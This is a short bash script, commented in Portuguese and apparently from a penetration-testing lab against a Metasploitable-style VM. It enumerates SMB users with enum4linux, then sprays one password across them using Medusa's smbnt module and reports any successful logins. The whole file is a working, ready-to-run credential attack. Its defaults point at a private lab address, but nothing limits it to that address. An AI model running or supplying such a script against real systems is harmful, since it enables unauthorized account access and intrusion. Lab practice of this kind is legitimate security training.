#!/usr/bin/env bash
# =============================================================
# Password spraying em SMB com Medusa (módulo smbnt)
# Testa UMA senha contra VÁRIOS usuários enumerados.
# Uso: ./02_smb_spraying.sh <IP_ALVO> <SENHA>
# =============================================================
set -euo pipefail

ALVO="${1:-192.168.56.102}"
SENHA="${2:-msfadmin}"
DIR="$(cd "$(dirname "$0")/.." && pwd)"

echo "[*] Enumerando usuários via enum4linux..."
enum4linux -U "${ALVO}" | tee "${DIR}/images/enum_usuarios.txt"

echo "[*] Password spraying com a senha: ${SENHA}"
medusa -h "${ALVO}" \
       -U "${DIR}/wordlists/usuarios.txt" \
       -p "${SENHA}" \
       -M smbnt -t 1 \
       -O "${DIR}/images/resultado_smb.log"

echo "[+] Concluído."
grep "SUCCESS" "${DIR}/images/resultado_smb.log" || echo "    Nenhuma credencial válida."
